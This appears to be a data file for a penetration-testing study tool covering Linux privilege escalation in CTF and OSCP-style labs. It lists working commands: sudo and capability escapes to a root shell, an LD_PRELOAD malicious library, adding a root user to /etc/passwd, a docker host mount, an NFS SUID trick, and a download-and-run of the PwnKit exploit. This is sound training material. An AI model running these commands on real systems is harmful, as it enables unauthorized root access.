// ============================================================
// NullPath Domain — Linux Privilege Escalation
// ============================================================

import { DomainId, AttackPhase, Difficulty, HTBFrequency } from '../schema.js';

export const domainData = {
  id: DomainId.LINUX_PRIVESC,
  name: 'Linux Privilege Escalation',
  tagline: 'From www-data to root — every vector mapped.',

  overview: {
    description: `Linux privilege escalation is the process of elevating access from a low-privilege user (typically www-data or a service account) to root. In CTF/HTB environments, privesc is almost always required after gaining a foothold. The key is systematic enumeration — run LinPEAS, check the obvious vectors (sudo, SUID, cron), then dig deeper into less common paths (capabilities, NFS, kernel exploits).`,
    whyItMatters: [
      'Required on 95%+ of HTB/OSCP Linux machines after gaining foothold',
      'sudo misconfigurations alone account for ~30% of all Linux privesc paths',
      'SUID binaries are the second most common vector',
      'Understanding multiple vectors lets you chain them when single vectors are patched',
      'The same techniques apply to real-world engagements',
    ],
    prerequisites: [
      'Basic Linux command line (ls, cat, find, grep)',
      'Understanding of Linux file permissions (rwx, SUID, SGID)',
      'Familiarity with cron, systemd services, and process management',
      'Basic shell scripting',
    ],
    osFrequency: { htb: HTBFrequency.COMMON, oscp: HTBFrequency.COMMON, realWorld: HTBFrequency.COMMON },
  },

  attackSurface: {
    entryPoints: [
      { name: 'sudo -l', description: 'Check what commands the current user can run as root. The single most important check.', phase: AttackPhase.PRIVESC },
      { name: 'SUID/SGID binaries', description: 'Find binaries that run with owner privileges regardless of who executes them.', phase: AttackPhase.PRIVESC },
      { name: 'Cron jobs', description: 'Scheduled tasks running as root with writable scripts or path injection.', phase: AttackPhase.PRIVESC },
      { name: 'Capabilities', description: 'Fine-grained privileges assigned to binaries (cap_setuid, cap_dac_override).', phase: AttackPhase.PRIVESC },
      { name: 'Writable /etc/passwd', description: 'Direct root account creation if /etc/passwd is world-writable.', phase: AttackPhase.PRIVESC },
      { name: 'Kernel exploits', description: 'Unpatched kernel vulnerabilities (DirtyPipe, DirtyCow, etc.).', phase: AttackPhase.PRIVESC },
      { name: 'Docker group', description: 'Users in the docker group can mount the host filesystem.', phase: AttackPhase.PRIVESC },
      { name: 'NFS no_root_squash', description: 'Mount NFS share and create SUID binary as root.', phase: AttackPhase.PRIVESC },
    ],
    commonMisconfigurations: [
      'sudo ALL=(ALL) NOPASSWD for specific binaries listed on GTFOBins',
      'SUID on editors (vim, nano), interpreters (python, perl), or file managers (cp, mv)',
      'Cron scripts in writable directories or with relative PATH commands',
      'LD_PRELOAD or LD_LIBRARY_PATH set in sudo environment',
      'Writable /etc/passwd or /etc/shadow',
      'Wildcard injection in cron scripts using tar, chown, rsync',
      'Misconfigured capabilities (cap_setuid+ep on python, perl)',
      'SSH keys readable by current user in other users\' home directories',
    ],
  },

  techniques: [
    {
      id: 'sudo-abuse',
      name: 'Sudo Misconfigurations',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'Check sudo -l for commands runnable as root. Cross-reference with GTFOBins for escape sequences. The #1 privesc vector.',
      steps: [
        { command: 'sudo -l', description: 'List what the current user can run with sudo' },
        { command: 'sudo vim -c ":!/bin/bash"', description: 'GTFOBins: vim sudo escape' },
        { command: 'sudo python3 -c \'import os; os.system("/bin/bash")\'', description: 'GTFOBins: python sudo escape' },
        { command: 'sudo env /bin/bash', description: 'GTFOBins: env sudo escape' },
        { command: 'sudo awk \'BEGIN {system("/bin/bash")}\'', description: 'GTFOBins: awk sudo escape' },
        { command: 'sudo find / -exec /bin/bash \\;', description: 'GTFOBins: find sudo escape' },
      ],
      indicators: [
        'sudo -l shows (root) NOPASSWD: /usr/bin/<binary>',
        'Binary is listed on GTFOBins with sudo section',
        'Custom scripts runnable with sudo',
      ],
      tools: ['linpeas', 'lse'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'suid-sgid',
      name: 'SUID/SGID Binary Abuse',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'Find binaries with the SUID bit set (runs as owner, typically root). Check GTFOBins for known escalation methods.',
      steps: [
        { command: 'find / -perm -4000 -type f 2>/dev/null', description: 'Find all SUID binaries' },
        { command: 'find / -perm -2000 -type f 2>/dev/null', description: 'Find all SGID binaries' },
        { command: '/usr/bin/custom-suid-binary', description: 'Run suspicious SUID binaries to analyze behavior' },
        { command: 'strings /usr/bin/custom-suid-binary', description: 'Check for relative path calls (path hijacking)' },
        { command: 'ltrace /usr/bin/custom-suid-binary 2>&1', description: 'Trace library calls for command injection points' },
      ],
      indicators: [
        'Non-standard binaries with SUID bit',
        'Custom SUID binaries calling other programs by relative path',
        'SUID binaries that accept user input',
      ],
      tools: ['linpeas', 'lse'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'cron-jobs',
      name: 'Cron Job Exploitation',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'Identify cron jobs running as root that reference writable scripts, use wildcards, or rely on relative PATHs.',
      steps: [
        { command: 'cat /etc/crontab', description: 'Check system crontab' },
        { command: 'ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/', description: 'Check cron directories' },
        { command: 'crontab -l', description: 'Check current user crontab' },
        { command: 'cat /var/spool/cron/crontabs/*', description: 'Check all user crontabs (if readable)' },
        { command: 'pspy64', description: 'Monitor running processes to discover hidden cron jobs' },
      ],
      indicators: [
        'Cron scripts in writable directories',
        'Scripts using wildcards with tar, chown, rsync',
        'Cron jobs with relative PATH references',
        'pspy shows periodic root processes',
      ],
      tools: ['pspy', 'linpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'capabilities',
      name: 'Linux Capabilities Abuse',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Capabilities provide fine-grained privilege control. Certain capabilities on interpreters or binaries allow privilege escalation.',
      steps: [
        { command: 'getcap -r / 2>/dev/null', description: 'Find all binaries with capabilities set' },
        { command: '/usr/bin/python3 -c \'import os; os.setuid(0); os.system("/bin/bash")\'', description: 'cap_setuid on python → root shell' },
        { command: '/usr/bin/perl -e \'use POSIX qw(setuid); setuid(0); exec "/bin/bash";\'', description: 'cap_setuid on perl → root shell' },
      ],
      indicators: [
        'cap_setuid+ep on interpreters (python, perl, ruby)',
        'cap_dac_override on file utilities (tar, cp)',
        'cap_net_bind_service on unusual binaries',
      ],
      tools: ['linpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'path-hijack',
      name: 'PATH Hijacking',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'When a SUID binary or cron script calls another program by relative path, create a malicious version in a writable PATH directory.',
      steps: [
        { command: 'echo $PATH', description: 'Check current PATH order' },
        { command: 'strings /usr/bin/target-suid | grep -v "/"', description: 'Find relative path calls in SUID binary' },
        { command: 'echo "/bin/bash" > /tmp/service && chmod +x /tmp/service', description: 'Create malicious binary' },
        { command: 'export PATH=/tmp:$PATH && /usr/bin/target-suid', description: 'Prepend writable dir and run SUID binary' },
      ],
      indicators: [
        'SUID binary calls "service", "curl", "date" etc. without full path',
        'Cron script uses relative commands',
        'ltrace/strace shows relative path system() or exec() calls',
      ],
      tools: ['linpeas', 'pspy'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'ld-preload',
      name: 'LD_PRELOAD / LD_LIBRARY_PATH',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'If sudo preserves LD_PRELOAD or LD_LIBRARY_PATH environment variables, inject a malicious shared library to escalate.',
      steps: [
        { command: 'sudo -l', description: 'Check for env_keep += LD_PRELOAD' },
        { command: 'cat << EOF > /tmp/shell.c\n#include <stdio.h>\n#include <stdlib.h>\nvoid _init() {\n  setuid(0); setgid(0);\n  system("/bin/bash");\n}\nEOF', description: 'Write malicious shared library source' },
        { command: 'gcc -fPIC -shared -nostartfiles -o /tmp/shell.so /tmp/shell.c', description: 'Compile shared library' },
        { command: 'sudo LD_PRELOAD=/tmp/shell.so /usr/bin/allowed-binary', description: 'Run any allowed sudo command with LD_PRELOAD' },
      ],
      indicators: [
        'sudo -l shows env_keep += LD_PRELOAD',
        'sudo -l shows env_keep += LD_LIBRARY_PATH',
      ],
      tools: ['linpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'writable-passwd',
      name: 'Writable /etc/passwd or /etc/shadow',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'If /etc/passwd is writable, add a root-level user. If /etc/shadow is readable, crack hashes.',
      steps: [
        { command: 'ls -la /etc/passwd /etc/shadow', description: 'Check permissions' },
        { command: 'openssl passwd -1 -salt abc password123', description: 'Generate password hash' },
        { command: 'echo "hacker:$1$abc$<hash>:0:0:root:/root:/bin/bash" >> /etc/passwd', description: 'Add root user to /etc/passwd' },
        { command: 'su hacker', description: 'Switch to new root user' },
      ],
      indicators: [
        '/etc/passwd is world-writable (-rw-rw-rw-)',
        '/etc/shadow is readable by current user',
      ],
      tools: ['linpeas', 'john', 'hashcat'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'docker-group',
      name: 'Docker Group Escape',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'Users in the docker group can mount the host filesystem into a container and access everything as root.',
      steps: [
        { command: 'id', description: 'Check if current user is in docker group' },
        { command: 'docker images', description: 'List available images' },
        { command: 'docker run -v /:/mnt --rm -it alpine chroot /mnt bash', description: 'Mount host root → chroot → full root access' },
        { command: 'docker run -v /root:/mnt --rm -it alpine cat /mnt/root.txt', description: 'Quick flag grab' },
      ],
      indicators: [
        'User is in docker group (id shows docker)',
        'Docker socket is accessible (/var/run/docker.sock)',
      ],
      tools: ['linpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'nfs-nosquash',
      name: 'NFS no_root_squash',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'NFS shares exported with no_root_squash allow mounting and creating SUID files as root from the attacker machine.',
      steps: [
        { command: 'cat /etc/exports', description: 'Check NFS export config on target' },
        { command: 'showmount -e {target}', description: 'List NFS exports from attacker' },
        { command: 'mount -o rw {target}:/share /mnt', description: 'Mount the NFS share' },
        { command: 'cp /bin/bash /mnt/bash && chmod +s /mnt/bash', description: 'Copy bash and set SUID' },
        { command: '/share/bash -p', description: 'Run SUID bash on target for root shell' },
      ],
      indicators: [
        '/etc/exports contains no_root_squash',
        'NFS ports open (2049/TCP)',
      ],
      tools: ['nmap', 'linpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'kernel-exploits',
      name: 'Kernel Exploits',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.ADVANCED,
      description: 'Exploit unpatched kernel vulnerabilities for instant root. Last resort — check other vectors first.',
      steps: [
        { command: 'uname -a', description: 'Get kernel version' },
        { command: 'cat /etc/os-release', description: 'Get OS version' },
        { command: 'searchsploit linux kernel <version> privilege escalation', description: 'Search for kernel exploits' },
        { command: 'curl -L https://github.com/ly4k/PwnKit/raw/main/PwnKit -o pwnkit && chmod +x pwnkit && ./pwnkit', description: 'PwnKit (CVE-2021-4034) — works on most pre-2022 systems' },
      ],
      indicators: [
        'Old kernel version (< 5.10 for most exploits)',
        'No other privesc vectors found',
        'LinPEAS highlights kernel as potentially vulnerable',
      ],
      tools: ['linpeas', 'searchsploit', 'metasploit'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
  ],

  decisionTree: {
    root: 'Run LinPEAS first, then follow this order:',
    nodes: [
      {
        id: 'step1',
        question: '1. Check sudo -l',
        children: [
          { label: 'Can run commands as root → GTFOBins lookup', technique: 'sudo-abuse' },
          { label: 'LD_PRELOAD preserved → shared library injection', technique: 'ld-preload' },
        ],
      },
      {
        id: 'step2',
        question: '2. Check SUID binaries',
        children: [
          { label: 'Known SUID on GTFOBins → direct escalation', technique: 'suid-sgid' },
          { label: 'Custom SUID binary → strings/ltrace for path hijack', technique: 'path-hijack' },
        ],
      },
      {
        id: 'step3',
        question: '3. Check cron jobs',
        children: [
          { label: 'Writable cron script → inject reverse shell', technique: 'cron-jobs' },
          { label: 'Wildcard in tar/rsync → wildcard injection', technique: 'cron-jobs' },
        ],
      },
      {
        id: 'step4',
        question: '4. Check capabilities',
        children: [
          { label: 'cap_setuid on interpreter → root shell', technique: 'capabilities' },
        ],
      },
      {
        id: 'step5',
        question: '5. Check other vectors',
        children: [
          { label: 'Writable /etc/passwd → add root user', technique: 'writable-passwd' },
          { label: 'Docker group → mount host filesystem', technique: 'docker-group' },
          { label: 'NFS no_root_squash → SUID via NFS', technique: 'nfs-nosquash' },
          { label: 'Old kernel → kernel exploit (last resort)', technique: 'kernel-exploits' },
        ],
      },
    ],
  },

  tools: ['linpeas', 'lse', 'pspy', 'searchsploit', 'john', 'hashcat', 'metasploit'],
  relatedTechnologies: ['ssh', 'linux', 'docker'],

  seeAlso: {
    domains: ['windows-privesc', 'container-escape'],
    externalLinks: [
      { name: 'GTFOBins', url: 'https://gtfobins.github.io/' },
      { name: 'HackTricks — Linux PrivEsc', url: 'https://book.hacktricks.xyz/linux-hardening/privilege-escalation' },
      { name: 'PayloadsAllTheThings — Linux PrivEsc', url: 'https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md' },
    ],
  },
};

export default domainData;
